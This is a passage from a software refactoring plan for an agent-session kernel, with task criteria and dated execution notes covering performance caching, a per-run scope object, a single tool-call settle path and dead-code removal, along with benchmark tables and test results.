      - `repairUnansweredToolCalls` (`src/agent-session/history-repair.ts:32`; one caller, `replaceHistory`, `session.ts:1737`) runs only at run start, checkout and after compaction — never per turn (Task 1 (h)). The repair state is kept on the **session** across runs, keyed by leaf and tip; a run start extends from the last verified entry instead of re-walking the branch; compaction, checkout or a tip conflict drops it. Plan 243's call-id set (`RunToolCallIds`, `assemble.ts:390-394`) is seeded from the same state.
      - `resolveAutoCompact`'s per-turn `estimateAssemblyTokens(snapshot.messages)` (`session.ts:1458-1463`) is cached by snapshot identity (added by Task 1).
      - `requestOverheadTokens` (`assemble.ts:81-85`) caches the system-message and tool-declaration estimate by the identity of the system messages and the `tools` array; a new array or message recomputes.
      - `extendSnapshot` (`src/session-stores.ts:367-379`) stops copying three arrays per append (an append-only builder or persistent arrays); the "O(1)" comments at `:322` and `:362` become true or are corrected.
      - `input.ts:177-179` `flattenInputGroups` allocates one array of the final length, and `buildDefaultInputMessageGroups` (`:161`) stops copying the history first. `provider-kit/media.ts:111-112` uses the copy-free capability walk too.
      - The default compaction trigger: with no context window `session.ts:1484-1491` sets no trigger and posts one `kernelNote` (`:1523-1530`); this task documents that in `docs/agent.md:28` (no default change here).
    - Performance: On probe `kernel-run/p7.ts` (instant provider, compaction off, one tool call per run, limits off), ms per run at 12,000 entries is at most 3× the value at 400 entries (today 28.8 vs 2.2). `scripts/benchmark-session-turn.test.mjs` passes, and `scripts/budgets.json#sessionTurnOverhead.ceilings.maxGrowthRatio` is lowered to the measured value plus margin, with a dated reason (folds in backlog "Lower the session-turn-overhead growth ceilings after plan 228").
    - Code Quality: No new cache without a named invalidation rule; each cache is keyed by identity.
    - Security: Repair output is unchanged (byte-identical provider view), so a cached prompt prefix stays valid; the prefix-stability conformance suite proves it.
  - Approach:
    - Documentation Reviewed:
      - `src/content.ts:128-177`; `src/agent-session/history-repair.ts` (whole); `src/agent-session/session/assemble.ts:76-85`; `src/agent-session/helpers.ts:155-175`; `src/session-stores.ts:340-380`; `src/input.ts:160-180`
      - Review CPU profile (probe `kernel-run/p7prof.ts`): 26% `collectMessageContentBlocks`, 19% `repairUnansweredToolCalls`, ~16% copies, 6.5% `requestOverheadTokens`, 5% `memoPartBytes`, 4% `extendSnapshot`
      - `scripts/budgets.json` `sessionTurnOverhead`; Task 1 (h); plan 243 Task 2
    - Options Considered:
      - Rely on compaction to bound the branch — rejected: compaction is off for some hosts and a model with no context window gets no default trigger.
      - Repair in the store at append time — rejected: the stored branch is never written by repair (its contract), and the provider view must stay a pure function of the branch.
    - Chosen Approach:
      - Remove the per-turn whole-branch walks one by one, each behind an identity key, and pin the growth in the existing benchmark.
    - API Notes and Examples:
      ```bash
      timeout 600 bun code-reviews/2026-12-05-non-memory/probes/kernel-run/p7.ts   # before/after table in the task note
      ```
    - Files to Create/Edit:
      - `src/content.ts`, `src/provider-kit/media.ts`, `src/agent-session/history-repair.ts`, `src/agent-session/tool-call-ids.ts`, `src/agent-session/session.ts`, `src/agent-session/session/{assemble,types,provider-round}.ts`, `src/session-stores.ts`, `src/input.ts`, `src/agent-session/helpers.ts` (applied: `memoPartBytes` was the top self-time after the walks went)
      - `src/__tests__/run-cost-growth.test.ts` (created: the probe with a ratio assertion); `src/__tests__/history-repair.test.ts` (incremental equals full); `src/__tests__/content.test.ts`, `src/__tests__/session-snapshot-cache.test.ts`
      - `scripts/run-all-tests.mjs` (`SERIAL_ROOT_FILES`: the timing stage runs the ratio test, the root pool ignores it), `scripts/run-all-tests.test.mjs`; `packages/hosts/host-builder/data/` (regenerated)
      - `scripts/budgets.json` (`sessionTurnOverhead`, dated reason); `plans/backlog.md` (the one entry's status)
      - `docs/agent.md` (compaction default note), `docs/performance.md` (per-run cost), `CHANGELOG.md`
    - References:
      - kernel-run P1; probes `kernel-run/p7.ts`, `p7prof.ts`, `agg.ts`; REPORT §4 (first row); backlog "Lower the session-turn-overhead growth ceilings after plan 228"
  - Test Cases to Write:
    - `per_run_cost_growth_is_bounded` (probe p7: mean ms per run over a window at ~400 entries vs at ~8,000 entries, ratio ≤ 3): fails today (2.2 vs 17.5 ms, about 8×). About 2,000 runs on the mock provider; it runs in the timing-file stage with the other wall-clock budgets.
    - `incremental_repair_equals_full_repair`: property test over random branches with unanswered calls.
    - `capability_check_skips_when_no_modalities_declared`.
    - `overhead_estimate_recomputes_on_new_tools_array`.
    - `extend_snapshot_matches_rebuild`.
    - Prefix-stability conformance passes (byte-identical requests).
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no (performance only)
    - Docs pages to create/edit:
      - `docs/performance.md`: per-run cost note
      - `docs/agent.md`: default compaction trigger when the model has no context window
      - `CHANGELOG.md`: `## [Unreleased]`, Performance
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

  - Notes (executed 2026-12-12):
    - **What changed.**
      - **History repair kept on the session.** `history-repair.ts` gains `HistoryRepairState`, `buildHistoryRepair` and `extendHistoryRepair`. The state is keyed by the branch it verified: first and last entry id, entry count and message count. `extendHistoryRepair` walks only the new entries and returns `undefined`, changing nothing, in these cases:
        - the branch does not extend the kept one;
        - the tail holds a compaction;
        - the message count disagrees;
        - a tail result answers a call the view repaired;
        - a tool row follows trailing synthetic rows.
        In each case `rebuildHistory` repairs the whole branch and replaces the state.
      - The state is dropped in three places: `checkout`, `settleTipConflict`, and `replaceHistory` (the two compaction call sites). A resume whose suspension owns calls repairs whole and is never cached, because owned calls change the view.
      - `RunToolCallIds.addBase` shares the kept id set instead of copying it. `has`/`pick` read it too. A mid-run compaction adds a second base, so the set still only grows.
      - **Capability check** (`content.ts`): `assertMessagesSupportModelCapabilities` returns before reading any message when no input modality is declared. It then walks messages and blocks in place. `collectMessageContentBlocks` stays exported, unused by the kernel. `provider-kit/media.ts` collects media blocks with one loop, not `flatMap` + `filter`.
      - **`extendSnapshot`** (`session-stores.ts`) is lazy. `entries`/`messages` are getters built on first read in one copy: the nearest built ancestor plus a pending tail, shared by a chain of appends (a fork copies its prefix). `summaries` is the parent's own array unless a summary is appended. Snapshot objects are not retained, only arrays. The false "O(1)" comment at `:322` is corrected, and the `extendSnapshot` docblock states the amortized cost.
      - **Compaction vote.** `branchMessageTokens` caches `estimateAssemblyTokens(snapshot.messages)` per snapshot (WeakMap). `appendEntry` carries it to the extended snapshot as parent plus the new message (`carryBranchMessageTokens`), so with compaction on a turn does not re-estimate the branch.
      - **`requestOverheadTokens`**, amended: it walks in place, with no `filter` copy. **System messages are not cached.** Instructions and carried summaries are rebuilt on every send, so an identity key never hits; the profile showed only misses. The tool estimate is cached per `tools` array (`toolDeclarationTokens`, exported `@internal` for its test). `SessionHost.requestOverheadTokens` is now a memoized thunk (`() => number`) measured only when the vote reads it. With compaction off, nothing reads it.
      - **`input.ts`**: the history group is not copied first. `flattenInputGroups` pushes into one array. It is not a preallocated `new Array(length)`: that array is holey, and the profile showed every later walk over the request taking the slow path. `buildProviderMessages` returns the messages unchanged when no context, skill or declaration is folded in; otherwise it builds one array. The tail-segment append uses `concat` only when there is a tail. The `providerVisibleLoadedSkills` walk runs only when a loaded skill asks.
      - **`helpers.ts`**: the tentative item applied, because `memoPartBytes` was the top self-time after the walks went. `requestBytes(request, previous?)` reuses the previous request's part size when the part at the same position is the same object, and every other part goes through the identity memo. The session owns `requestPartSizes`, passed from `generateProviderTurn`. A stale entry costs only lookups, never a wrong size.
      - `setHistory` copies with a loop, not `push(...view)`, which passed the whole branch as call arguments.
    - **Measured** (probe `kernel-run/p7.ts`, cold, mean ms per run; load ~3–6):

      | Window | Before | After |
      | --- | --- | --- |
      | runs 1–100 (~400 entries) | 0.99 | 0.86–1.06 |
      | runs 1,001–2,000 (~8,000) | 4.39 | 0.73–0.98 |
      | runs 2,001–3,000 (~12,000) | 8.85 | 1.13–1.59 |

      The 12,000/400 ratio is 1.07–1.85×; the acceptance bar is ≤ 3×. Profile before: `content.ts:153` 21.5%, repair 19%, `flat`/`filter` 15.6%, `memoPartBytes` 5.1%, `extendSnapshot` 4.9%, `requestOverheadTokens` 4.7%. Profile after: only single linear passes per request remain (`requestBytes` loop, the request array, the provider-view copy, snapshot materialize). Each is a pointer copy or identity compare per message.
    - **Tests.**
      - `src/__tests__/run-cost-growth.test.ts` `per_run_cost_growth_is_bounded`, amended from the task text:
        - It compares the **median** run of runs 101–200 (~400–800 entries) with runs 1,901–2,000 (~7,600–8,000), after 300 JIT warm-up runs on a throwaway session. The median keeps one GC pause from deciding the result.
        - Measured 2.05–2.81× warm. Before the last three cuts it was 3.06–3.24×, so it fails on the earlier code. Against the original code it would be about 8×.
        - It runs in the serial timing stage. The new `SERIAL_ROOT_FILES` in `scripts/run-all-tests.mjs` adds it to the timing stage and passes `--path-ignore-patterns` to the parallel root pool. `scripts/run-all-tests.test.mjs` `timing-ratio root files run serially and are ignored by the parallel root pool` pins that.
        - **Risk:** at warm-up the margin is about 0.7×. If CI flakes, look at the remaining linear passes, not the bar.
      - `history-repair.test.ts`:
        - `incremental_repair_equals_full_repair`: 200 seeded branches of 60 steps, with provider-hosted calls, far-back results and non-message entries. At each "run start" it checks that the view, the repaired ids and the call-id set equal a full repair. It also asserts that the extension path ran more than 2,000 times.
        - `a_branch_that_does_not_extend_the_kept_one_is_refused`: sibling checkout, new compaction, a result for a repaired call; the state is unchanged.
      - `content.test.ts`:
        - `capability_check_skips_when_no_modalities_declared`: a message whose `content` getter throws proves it was not read.
        - `overhead_estimate_recomputes_on_new_tools_array`.
      - `session-snapshot-cache.test.ts` `extend_snapshot_matches_rebuild`: 40 appends with summaries, package state, forks from shared parents, and reads between appends; each equals `rebuildSessionContext`.
      - Prefix stability: `prefix-stability-conformance.test.ts` and the existing `repair_is_deterministic_and_prefix_stable` pass. Provider requests are byte-identical (the repair property test compares whole views).
    - **Budgets.** `scripts/budgets.json#sessionTurnOverhead.ceilings.maxGrowthRatio` went from 10 to 2.5 for both stores, with a dated reason. Five gate runs measured memory 0.60–0.67 and SQLite 0.92–1.04; a 1,000-run measurement gave 0.78 / 1.22. The backlog entry "Lower the session-turn-overhead growth ceilings after plan 228" is marked delivered.
    - **Runs.**
      - `bun run typecheck` passes.
      - `env -u CLAUDECODE bun run test`: build, timing benchmarks (with `per_run_cost_growth_is_bounded` and `benchmark-session-turn`), build race, workspace suites and examples pass.
      - The reds are in other uncommitted work, none in a file this task touched:
        - `host_libraries_import_only_allowlisted_kernel_names` (mcp-server `serve.ts`) and the network-free guard (openapi `credentials-caller.test.ts`);
        - the limits inventory (the three plan 253 constants Task 10 named), `biome lint .` (mcp-server/remote tests), phase54 package map / package-truth (root exports), and `host_builder_eval_criteria_preregistered` (the eval lock moves with `api.json`);
        - the budget gate: kernel bytes/rootExports/sourceLines, export counts, and the non-null counts of other directories.
      - This task adds no root export and no non-null assertion: `src` went from 595 to 581 after its own were removed. It adds about 250 kernel source lines to the `sourceLines` overrun that is left for whole-plan verification.
      - `release.mjs gate`: no compat shape diff, only the kernel budget lines.
      - `host-builder-index` regenerated, now fresh. `api.json` gains the `performance.md` doc link for `assertMessagesSupportModelCapabilities`; `errors.json` line numbers shift with `session.ts`.
    - **Baseline diff:** none (no public type changed; `SessionHost`, `RunToolCallIds` and `requestBytes` are internal).
    - **Docs:**
      - `docs/performance.md`: new section "Per-run cost on a long branch (plan 255 Task 11)" with the table and gates.
      - `docs/agent.md`: the `compaction` row says a model with no context window gets no default trigger and one `info` kernel note.
      - `CHANGELOG.md`: Unreleased → Performance (new heading).
    - **For later tasks.**
      - Task 12 (`RunScope`): `historyRepair` and `requestPartSizes` are **session** state by design, kept across runs, and must not move into the scope. `requestOverheadTokens` (the thunk) is also read across runs by the vote at run start. `activeToolCallIds` stays per run and keeps its `addBase` link.
      - Task 13: `rebuildHistory`/`setHistory` now split the cached and whole paths; keep `replaceHistory` dropping the state.
      - Task 14: `collectMessageContentBlocks` is a root export the kernel no longer uses (a removal candidate; it is public).

- [x] Task 12: A `RunScope` per run replaces the session's `active*` fields
  - Acceptance Criteria:
    - Functional:
      - Every per-run field Task 1 (e) lists (`activeRun`, `activeRunId`, `activeRedactor`, `activeLedger`, `activeEffectStore`, `activeOwnership`, `activePrincipal`, `activeChargeTo`, `activeIdempotencyKey`, `activeDurable`, `activeLoopCheckpoint`, `activeGatedRound`, `activeNestedRound`, `activeLimits`, `activeRecentToolCalls`, `activeLimitOutputBuffer`, `activeMetadata`, `activePromptVersion`, `activePackageUsage`, the steer queue, and the rest) moves into one `RunScope` object created by `executeRun` and referenced by the session as `session.runScope?: RunScope` (not `session.run`: that is the public `Session.run()` method). Run end drops the reference; `cleanupRun` (`persist.ts:338-395`) no longer clears fields one by one. Two fields outlive a run on purpose and stay on the session, renamed so no `active*` name is left: `durable` (was `activeDurable`; a suspension keeps it so a history rebuild between runs leaves the suspended calls to the resume) and `inputMeter` (was `activeInputMeter`; `contextMeter()` reads it after the run).
      - Compaction (`session/compaction-runner.ts`) and append/snapshot/history (`session/append.ts`) move to their own modules, and so do resume/continue (`session/resume.ts`), events/ledger/steers (`session/events.ts`), close/owned streams/run result/meter (`session/lifecycle.ts`), the `SessionContext` views (`session/views.ts`) and `fork` (`session/fork.ts`) — the two named regions alone left `session.ts` near 1,550 lines. The class keeps one-line delegates.
      - Behavior is unchanged: every existing kernel suite, loop conformance, store conformance and the reference host suite pass with no test edits except imports of moved internals and the tests that read the removed fields through casts.
    - Performance: No change (one object allocation per run).
    - Code Quality: `session.ts` falls below 1,000 lines; no `active*` field remains on the class; the `RunScope` type is internal (not exported).
    - Security: A run's redactor, ledger and ownership can no longer leak into the next run through a field cleanup that was missed.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session.ts:146-1742`; `src/agent-session/session/assemble.ts:827-1004`; `src/agent-session/session/persist.ts:320-381`; `src/agent-session/session/types.ts` (`SessionHost`)
      - REPORT §5 (`AgentSession` row); Task 1 (e)
    - Options Considered:
      - Split by file without a scope object — rejected: the defect class (K5) is fields set and cleared by hand, which a move does not change.
      - Make `RunScope` public — rejected: no package or host needs it; `SessionContext` is the package view.
    - Chosen Approach:
      - One per-run object, then mechanical extraction of the two large regions.
    - API Notes and Examples:
      ```ts
      interface RunScope { readonly id: string; readonly controller: AbortController; readonly redactor?: SecretRedactor; readonly limits: RunLimitTracker; … }
      ```
    - Files to Create/Edit:
      - `src/agent-session/session.ts`, `src/agent-session/session/{assemble,persist,tool-round,provider-round,types}.ts`
      - `src/agent-session/session/run-scope.ts`, `session/compaction-runner.ts`, `session/append.ts`, `session/resume.ts`, `session/events.ts`, `session/lifecycle.ts`, `session/views.ts`, `session/fork.ts` (created); `src/agent-session/continue.ts`
      - Tests that read the removed fields through casts: `session-tail-snapshot.test.ts`, `run-start-claim.test.ts`, `cost-catalog.test.ts`, `provider-round-cost.test.ts`
      - `packages/hosts/host-builder/data/errors.json` (regenerated: a throw site moved to `session/append.ts`)
      - `docs/performance.md` (the teardown sentence named the removed fields)
      - `scripts/budgets.json` (kernel source lines/bytes only if the gate reports growth; dated reason)
    - References:
      - kernel-run C1; REPORT §5
  - Test Cases to Write:
    - `no_run_field_survives_run_end` (`src/__tests__/run-scope.test.ts`): after a failed, a suspended and a succeeded run, the session holds no `RunScope`; the scope is live during the provider turn; a suspension keeps `durable`.
    - Every existing kernel suite passes unchanged (the proof of a behavior-preserving refactor).
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no
    - Docs pages to create/edit:
      - none — internal structure
  - Notes (executed 2026-12-12):
    - **What changed.**
      - `session/run-scope.ts`: the internal `RunScope` (id, controller, redactor, ledger, effect store, ownership, principal, `chargeTo`, idempotency key, metadata, prompt version, limits, output buffering, recent tool calls, run messages, prompt tail, steer queue and bytes, soft interrupt, provider turn abort, provider, package usage, tool-call ids, tool grant, skills, loop, loop history, loop checkpoint, loop turn, gated and nested rounds), `createRunScope`, and `liveRun(session)`.
      - `executeRun` builds the scope after every throwing step and sets `session.runScope` at the claim; `assembleRoundContext` gets it as `params.scope` and puts it on `RoundContext.scope`, so the round phases read `ctx.scope` with no non-null assertion.
      - `cleanupRun` takes the scope, sets `scope.settling = true` first, writes the finish record and session limits from the scope, then drops `session.runScope` (and clears the session-limits handler and `durable`) only if it is still this run's.
      - `SessionHost` lost all `active*`, `pendingSteer*`, `pendingSoftInterrupt` and `tailSegments` fields; `resolveRunProvider` returns the provider instead of setting a field.
      - `session.ts` is 981 lines (was 2,177). Class members lost `private`, because the `session/*` modules read them; the class is internal and never exported from a barrel. `tailSegments` is a getter over the live scope (the published `prefixStabilityConformance` helper reads `session.tailSegments`).
    - **The settling rule (behavior preserved).** The old `cleanupRun` cleared the run claim, run id, loop, loop checkpoint, loop history, gated/nested rounds, tool-call ids, provider turn abort and steer queue *first*, and the redactor, ledger, ownership, limits and the rest only in its `finally`. `scope.settling` reproduces that split: claim checks, `hasActiveRun`, `steer`, `abort`, the run-id stamps on `package_state`/`external_state` entries and the package-call seam, run-message capture, tip-conflict ownership, the suspension-owned calls and the history refill go through `liveRun()` and see no run while it settles; the finish record's redactor, ledger and ownership, `emit`, `redact` and `appendNow` still read the settling scope. A run that claims the session while another settles keeps its own scope (the old `finally` would have wiped its fields).
    - **Plan text corrected.** `session.run?: RunScope` is `session.runScope`; the module list grew (the two named regions alone left about 1,550 lines).
    - **Tests touched.** `session-tail-snapshot.test.ts` (asserts `runScope`/`durable` instead of four fields), `run-start-claim.test.ts` (reads `runScope.limits`), `cost-catalog.test.ts` and `provider-round-cost.test.ts` (host bags carry `runScope: { ledger, ownership }`). New: `run-scope.test.ts`.
    - **Checks.**
      - `bun run typecheck` green; `biome lint` and `biome format` clean on `src/agent-session` and the touched tests.
      - `bun test --timeout=0 src`: 8,241 pass, 5 fail, the same five before and after the extraction and none in this task's code. Two gate tests fail on other uncommitted work (`host-surface-gate`: `packages/hosts/mcp-server/src/serve.ts` imports `SessionNotFoundError`; `network-free-guard`: the untracked `packages/tools/openapi/src/__tests__/credentials-caller.test.ts`). Three browser-tool tests fail only in the combined run and pass alone.
      - Reference host 84/0, hosts 1,106/0, extensions 1,402/1 (`detectors_scan_linear_time`, a load-flaky timing test; 2/0 alone).
      - `docs.test.ts` 71/0. `host-builder-index --check` fresh after regenerating `errors.json`. The plan's named suites 191/3, the three in `scripts/limits-inventory.test.mjs`, which reports unlisted constants in files this task did not touch (`keyring`, `contribution-parsing`, `manifest/install`).
    - **Budgets.** `kernel.fileCount` 382 → 390 (+8 modules) and `kernel.sourceLines` 50,181 → 50,583 (+402, measured on `src/agent-session` with the gate's own line count), both with dated reasons. The kernel tarball gate still fails on growth from other uncommitted work: sourceLines +544, packed/unpacked bytes, rootExports +77; this task adds no export. The non-null assertion count in `src/agent-session` went from 22 to 20 (Biome's `--only=style/noNonNullAssertion`, the gate's own measure); the `src` total (580 vs 570) is over on other work.
    - **No exports moved** (`RunScope` is internal), so there is no compat baseline diff and no retired public name.
    - **For later tasks.** Task 14's `keepNewest*`/`keepLinksEntry` now live in `session/compaction-runner.ts:293-335`, `isCompactionEntryData` is used in `session/compaction-runner.ts:226` and `session/fork.ts:72`, and `applyPendingSteers`'s `_metadata` is in `session/events.ts:142` and the `session.ts:835` delegate (Task 14 amended). Task 13's `assembleRoundContext` now starts at `assemble.ts:382` and takes `scope`.
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

- [x] Task 13: Split `assembleRoundContext` and give `dispatchToolCallInScope` one settle path
  - Acceptance Criteria:
    - Functional:
      - `assembleRoundContext` (`assemble.ts:382-816` after Task 12) is split into a turn-request builder (the `assemble` closure and its `lastSummaryTokens`/`lastAssembly` state, as an object with explicit state) and the overflow retry (`:620-653`) as its own function. The closure object it returns is unchanged in shape.
      - `dispatchToolCallInScope` (`src/tools.ts:417-576`) routes every exit that settles (six kinds: unknown tool, filtered, denied, validation failure, success, thrown, plus the ambiguous-effect exit) through one `settleToolCall` helper that emits `tool.completed` and appends the ledger row once. Effect-store transitions (including plan 243 Task 5's size fallback) happen before `settle`, not interleaved with it.
      - Behavior is unchanged: tool conformance, tool-effect store conformance, loop conformance and the kernel suites pass with no expectation edits.
    - Performance: No change.
    - Code Quality: Each function scores at most 40 on Biome's cognitive complexity (plan 267 Task 3's measure); no exit path emits or appends on its own.
    - Security: One place decides what a settled call records, so a new exit path cannot skip the ledger.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session/assemble.ts:323-735`; `src/tools.ts:402-560`; REPORT §5 (`dispatchToolCallInScope` row: K3 sat there)
    - Options Considered:
      - Leave both and rely on tests — rejected: K3 and K5 are defects inside exactly these shapes.
    - Chosen Approach:
      - Extract the two order-dependent regions; one settle helper.
    - API Notes and Examples:
      ```ts
      const settle = (status: ToolCallStatus, result: ToolResult): ToolResult => { emitCompleted(status, result); appendLedger(status, result); return result; };
      ```
    - Files to Create/Edit:
      - `src/agent-session/session/assemble.ts`, `src/agent-session/session/turn-request.ts` (created), `src/tools.ts`
      - `src/__tests__/tool-dispatch-settle.test.ts` (created)
      - `scripts/budgets.json` (kernel `fileCount`, `sourceLines`, `rootExports` and `exportCounts["@arnilo/prism"]`, dated reasons)
      - `packages/hosts/host-builder/data/errors.json` (regenerated: throw sites moved)
    - References:
      - kernel-run C2, kernel-run C3; plan 243 Task 5
  - Test Cases to Write:
    - `every_dispatch_exit_appends_one_ledger_row` (`src/__tests__/tool-dispatch-settle.test.ts`): table over nine exits (unknown tool, filtered, denied by trust, invalid arguments, validation failure, denied before execute, success, thrown, ambiguous durable effect), each yields exactly one `tool.completed` and one terminal ledger row with the same status, reason, result and error.
    - Existing conformance suites pass unchanged.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no
    - Docs pages to create/edit:
      - none — internal structure
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`

  - Notes (executed 2026-12-12):
    - **What changed.**
      - `session/turn-request.ts` (new): `TurnRequestBuilder` holds the state the closures shared (`lastSummaryTokens`, `lastAssembly`) as fields. `assemble()` is the per-turn entry (the `maxTurns` charge, the per-turn compaction vote, the recorded assembly); `build()` is the old `buildTurnRequest`, with the per-turn tool selection (hidden package tools, `RunOptions.tools` clamp, `ctx.turnAllow`) in a private `turnTools()`. `retryAfterOverflow(ctx, builder, overflow, send)` is the provider-overflow retry: compact once, rebuild from `builder.lastAssembly`, retry once. `hiddenPackageTools` moved with it (its only caller).
      - `assembleRoundContext` builds one `TurnRequestBuilder`; `loopInternals.assemble` delegates to it, `generate`'s `send` reads `turnRequests.lastSummaryTokens`, and its overflow catch is one call to `retryAfterOverflow`. The `RoundContext` and `LoopInternals` it returns keep their shape.
      - `src/tools.ts`: `dispatchToolCallInScope` charges `maxToolCalls`, calls `resolveToolCall` (prechecks, trust, argument and validator checks, effect claim, `beforeExecute`), which ends in `executeToolCall` (started event and row, `markDispatched`, execution, redaction, `completeEffect`) or `failedSettlement` (a throw). Each returns a `ToolCallSettlement` (`status`, `result`, `reason?`, `bestEffort?`) after its effect-store transition, and `settleToolCall` is the one place that emits `tool.completed` and appends the terminal ledger row. `blocked`, `finishUnknownEffect` and the two inline emit/append blocks are gone; `checkCall` returns a settlement instead of recording one; `unknownEffectSettlement` marks the effect `unknown` and returns the settlement.
      - Plan 243 Task 5's size fallback is `completeEffect`: both `complete` attempts finish before the settlement is built.
    - **Behavior preserved, including two quirks.** (1) `bestEffort`: the success path (the old outer `catch` returned `completedResult` when the emit or append threw) and the ambiguous-effect path (the old `try/catch` in `finishUnknownEffect`) swallow an `emit`/ledger failure, and an `emit` throw still skips the append. Blocked and thrown-tool settlements propagate it, as before. (2) A completed durable effect that replays (`begin` returns `existing`) settles nothing: no `tool.completed`, no terminal row, exactly as before. `dispatchToolCallInScope` returns it as `{ replayed }`, the one outcome that skips `settleToolCall`; recorded in Further Actions for an owner call, since adding an event there changes what hosts see.
    - **Complexity** (Biome `noExcessiveCognitiveComplexity`, plan 267's measure): `dispatchToolCallInScope` 49 → split, the highest function in `src/tools.ts` now 16 (`resolveToolCall`). `assembleRoundContext` 29 → 29 (Biome scores nested closures apart; the `generate` closure, 22–24 with the inline retry, no longer reports over 15, and `buildTurnRequest`'s body is now `build`/`turnTools`, each under 15). Still over 40 in `assemble.ts` and not in this task's scope: `resolveAskDecisions` (50) and `executeRun` (60), handed to plan 267 Task 1 (a).
    - **Non-null assertions** in `src`: 580 → 573 (the five `tool!`, `result.error!` and one more gone; `resolveToolCall` narrows `tool` itself).
    - **Checks.**
      - The new test passed against the old code first (it characterizes today's behavior) and passes after.
      - `bun run typecheck` green; `biome lint` clean on the touched files (the `organizeImports` notice on `src/tools.ts` is from HEAD, and `bun run lint` runs `biome lint`).
      - `bun test --timeout=0 src`: 8,242 pass, 5 fail, the same five Task 12 recorded (host-surface gate, network-free guard, three browser-tool tests that fail only in the combined run). Tool suites 188/0, the reference host 84/0, hosts 1,107/0, extensions 1,402/1 and then 1,403/0 on a rerun (`actor_is_the_session_ownership`, a pure `sessionIdentity` unit test, failed once in the combined run and passes 3/3 alone). `docs.test.ts` + `host-builder-index.test.mjs` 78/0, host-builder 82/0.
    - **Budgets** (`scripts/budget-gate.test.mjs`): `kernel.fileCount` 390 → 391 (+1, `turn-request.ts`, now passes), `kernel.sourceLines` 50,583 → 50,658 (+75, measured with the gate's own count over the three files), `kernel.rootExports` and `exportCounts["@arnilo/prism"]` 1,705 → 1,707 (+2: `TurnRequestBuilder`, `retryAfterOverflow`, internal, not on a barrel), all with dated reasons. The gate still fails on other uncommitted work only: sourceLines +544, packed/unpacked bytes, rootExports +66, host and extension export counts, and non-null counts outside `src/tools.ts`.
    - `packages/hosts/host-builder/data/errors.json` regenerated: line moves only (`ERR_PRISM_LOOP_*` in `assemble.ts`, `ERR_PRISM_TOOL_EFFECT_PRE_DISPATCH` in `tools.ts`).
    - **No public export moved**, so there is no compat baseline diff and no retired name. `docs/_evidence/*` still names `buildTurnRequest`/`finishUnknownEffect`; those are dated records and stay.
    - **For Task 14** (amended): `ALL_TOOL_CAPABILITY_KINDS` in `assemble.ts` is now at `:118`, `_lastAssistantText` at `:333`; the `isSuspended || isLoopStateError || isDelegationSuspended` check `isRunControlError` replaces is in `resolveToolCall` (`src/tools.ts:537`); `isSuspended` is also used at `:535` and `isDelegationSuspended` in `failedSettlement` (`:637`).

- [x] Task 14: Remove the run path's duplicates and dead code
  - Acceptance Criteria:
    - Functional:
      - `keepNewestRunCheckpoint` and `keepNewestSessionLimits` (moved by Task 12 to `session/compaction-runner.ts:293-327`) become one helper that takes a predicate and computes `throughIndex` once. `keepLinksEntry` (`:330`) keeps the *oldest* match and prepends its id (Task 1), so it uses the same helper only with an explicit `pick: "oldest"` and placement, or stays separate; compaction output is byte-identical either way.
      - `isCompactionEntryData` exists once, with the stricter `compaction.ts:110` body (it also checks `strategy`/`trigger`; already used by `session.ts` and the SQL tail reads in `store-codecs/src/branch-tail.ts:27`). The definition moves to `src/session-stores.ts` (replacing the looser one at `:775`) and `compaction.ts` re-exports it for the public barrel, because `compaction.ts:6` already imports `session-stores.ts`. No store test depends on the looser one (Task 1).
      - `ALL_TOOL_CAPABILITY_KINDS` exists once (`src/tools.ts:127`); `assemble.ts:118` (after Task 13) imports it.
      - `throwIfAborted` exists once in the run path, at `src/loop/dispatch.ts:18-20`; `src/agent-session/helpers.ts:152` re-exports it for the session modules (`helpers.ts:16` already imports `../loop/index.js`; the reverse would cycle); `throwIfAbortedSignal` (which takes an optional signal) stays in `helpers.ts`. `isRunControlError` (`dispatch.ts:195-201`) is the one predicate; `src/tools.ts:537` (`resolveToolCall`, after Task 13) uses it (`isSuspended` stays for `:535`, `isDelegationSuspended` for `failedSettlement` at `:637`).
      - Dead code deleted: `_lastAssistantText` (`assemble.ts:333-349` after Task 13); the unused `_metadata` parameter of `applyPendingSteers` (after Task 12: `session/events.ts:142`, the delegate at `session.ts:835`, `session/types.ts`, and the caller in `assemble.ts`).
      - `RunOptions.idempotencyKey` dedup (decided by Task 1): it is reachable — memory (`session-stores.ts:548-553`), SQLite, Postgres and JSONL all dedup before the tip check, and store conformance (`testing/store-conformance.ts:282-288`) requires it. The dedup stays everywhere; `docs/agent.md` states what the key does (a duplicate append rejects with `idempotencyDuplicate`; the ledger correlates runs by it). The agent-level key + `checkout()` misfire is recorded in Further Actions for an owner call. No public type changes.
    - Performance: n/a.
    - Code Quality: No duplicate definitions in the run path; `bun run lint` green.
    - Security: The stricter `isCompactionEntryData` is used everywhere, so a malformed compaction entry is rejected on every path.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/session.ts:1316`, `:1780-1822`; `src/compaction.ts:110`; `src/session-stores.ts:540-560`, `:782`; `src/tools.ts:126-134`, `:720-734`; `src/loop/dispatch.ts:18`, `:151-157`; `src/agent-session/helpers.ts:140-148`
      - kernel-run "Simplification, duplication, dead code"
    - Options Considered:
      - Leave the speculative dedup alone — rejected: an unreachable branch in a store contract misleads store authors; the task decides with evidence.
    - Chosen Approach:
      - One definition each; delete what nothing calls.
    - API Notes and Examples:
      ```ts
      function keepNewest(entries, data, match: (entry: SessionEntry) => boolean): CompactionEntryData { … }
      ```
    - Files to Create/Edit:
      - `src/agent-session/session.ts`, `src/agent-session/session/{assemble,types,compaction-runner,events,fork}.ts`, `src/compaction.ts`, `src/session-stores.ts`, `src/tools.ts`, `src/loop/dispatch.ts`, `src/agent-session/helpers.ts`
      - `packages/extensions/store-sqlite/src/persistence.ts`, `packages/extensions/store-postgres/src/persistence.ts` (read only; edited only if the dedup decision needs parity)
      - `docs/agent.md` (`idempotencyKey`, only if its meaning is clarified), `CHANGELOG.md`
    - References:
